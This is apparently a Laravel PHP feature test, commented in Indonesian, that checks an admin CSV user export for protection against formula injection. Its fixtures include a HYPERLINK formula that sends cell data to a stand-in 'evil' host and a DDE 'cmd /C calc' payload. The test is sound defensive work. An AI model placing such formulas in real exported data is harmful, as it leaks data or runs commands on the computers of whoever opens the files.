<?php

namespace Tests\Feature;

use App\Models\User;
use Illuminate\Foundation\Http\Middleware\PreventRequestForgery;
use Illuminate\Foundation\Testing\DatabaseTransactions;
use Spatie\Permission\Models\Role;
use Tests\TestCase;

/**
 * CAN-010: CSV formula injection pada export daftar user (admin).
 *
 * Sel string yang diawali karakter formula (= + - @ tab/CR) harus diberi
 * prefix apostrof agar tidak dieksekusi Excel/Sheets; sel lain tidak berubah.
 */
class AdminUsersExportCsvSafetyTest extends TestCase
{
    use DatabaseTransactions;

    protected function setUp(): void
    {
        parent::setUp();

        $this->withoutMiddleware(PreventRequestForgery::class);

        foreach (['system_admin', 'admin', 'dosen', 'mahasiswa'] as $role) {
            Role::firstOrCreate(['name' => $role, 'guard_name' => 'web']);
        }
    }

    private function systemAdmin(): User
    {
        Role::firstOrCreate(['name' => 'system_admin', 'guard_name' => 'web']);

        $uid = str_replace('.', '', uniqid('', true));
        $sys = User::create([
            'name' => 'Sys Admin CSV',
            'email' => "sys-csv-{$uid}@audit.test",
            'password' => bcrypt('x'),
            'registration_status' => 'active',
            'nim' => "SYS-CSV-{$uid}",
            'whatsapp' => '628',
        ]);
        $sys->assignRole('system_admin');

        return $sys;
    }

    private function makeUser(array $attributes = []): User
    {
        $uid = str_replace('.', '', uniqid('', true));

        $user = User::create(array_merge([
            'name' => 'User CSV '.$uid,
            'email' => "csv-{$uid}@audit.test",
            'password' => bcrypt('x'),
            'registration_status' => 'active',
            'nim' => 'CSV-'.$uid,
            'whatsapp' => '628',
        ], $attributes));

        $user->assignRole('mahasiswa');

        return $user;
    }

    /**
     * Ambil isi export sebagai [header, rows] hasil str_getcsv(';').
     *
     * @return array{0: array<int, string>, 1: array<int, array<int, string>>}
     */
    private function exportRows(): array
    {
        $response = $this->actingAs($this->systemAdmin())->get(route('admin.users.export'));

        $response->assertOk();
        $this->assertStringContainsString('text/csv', (string) $response->headers->get('Content-Type'));

        $content = $response->streamedContent();
        $this->assertNotSame('', $content, 'Export CSV tidak boleh kosong.');
        // Buang BOM UTF-8 di awal sebelum memecah baris.
        $content = preg_replace('/^\xEF\xBB\xBF/', '', $content);

        $lines = preg_split('/\r?\n/', trim($content));
        $rows = [];
        foreach ($lines as $line) {
            if ($line === '') {
                continue;
            }
            $rows[] = str_getcsv($line, ';');
        }

        return [array_shift($rows), $rows];
    }

    /**
     * @param  array<int, array<int, string>>  $rows
     * @return array<int, string>
     */
    private function rowForEmail(array $rows, string $email): array
    {
        foreach ($rows as $row) {
            if (($row[2] ?? null) === $email) {
                return $row;
            }
        }

        $this->fail("Baris CSV untuk email {$email} tidak ditemukan.");
    }

    public function test_nama_dengan_formula_hyperlinked_diberi_prefix_apostrof(): void
    {
        $name = '=HYPERLINK("http://evil/?x="&A1,"klik")';
        $user = $this->makeUser(['name' => $name]);

        [$header, $rows] = $this->exportRows();

        $this->assertSame('Nama', $header[1], 'Kolom ke-2 header harus Nama.');
        $row = $this->rowForEmail($rows, $user->email);

        $this->assertSame("'=HYPERLINK(\"http://evil/?x=\"&A1,\"klik\")", $row[1]);
        $this->assertStringStartsWith("'=", $row[1]);
        $this->assertNotSame($name, $row[1], 'Nama berawalan = tidak boleh ditulis tanpa prefix.');
    }

    public function test_nama_berawalan_plus_minus_at_diberi_prefix_apostrof(): void
    {
        $names = [
            "+cmd|' /C calc'!A0",
            '-2+3',
            '@SUM(1+1)',
        ];

        $users = [];
        foreach ($names as $name) {
            $users[$name] = $this->makeUser(['name' => $name]);
        }

        [$header, $rows] = $this->exportRows();

        foreach ($names as $name) {
            $row = $this->rowForEmail($rows, $users[$name]->email);
            $this->assertSame("'".$name, $row[1], "Nama '{$name}' harus diawali apostrof.");
            $this->assertSame('Nama', $header[1]);
        }
    }

    public function test_nim_dengan_formula_diberi_prefix_apostrof(): void
    {
        $user = $this->makeUser(['name' => 'Nim Formula', 'nim' => '=1+1']);

        [$header, $rows] = $this->exportRows();

        $this->assertSame('Identifier', $header[3], 'Kolom ke-4 header harus Identifier.');
        $row = $this->rowForEmail($rows, $user->email);

        $this->assertSame("'=1+1", $row[3]);
        $this->assertStringStartsWith("'=", $row[3]);
    }

    public function test_nama_normal_tidak_diubah(): void
    {
        $user = $this->makeUser(['name' => 'Budi Santoso']);

        [, $rows] = $this->exportRows();

        $row = $this->rowForEmail($rows, $user->email);

        $this->assertSame('Budi Santoso', $row[1]);
        $this->assertStringStartsNotWith("'", $row[1]);
    }

    public function test_header_csv_tetap_sama(): void
    {
        $response = $this->actingAs($this->systemAdmin())->get(route('admin.users.export'));

        $response->assertOk();

        $content = $response->streamedContent();
        // fputcsv meng-quote sel yang memuat spasi ("Email Verified"), jadi
        // keutuhan header diuji lewat hasil parse, bukan teks mentah.
        $this->assertStringStartsWith("\xEF\xBB\xBF", $content, 'BOM UTF-8 tidak boleh hilang.');

        $firstLine = preg_replace('/^\xEF\xBB\xBF/', '', strtok($content, "\n"));
        $header = str_getcsv($firstLine, ';');

        $this->assertSame(
            ['ID', 'Nama', 'Email', 'Identifier', 'Roles', 'Status', 'Institusi', 'Email Verified', 'Terdaftar'],
            $header
        );
    }
}
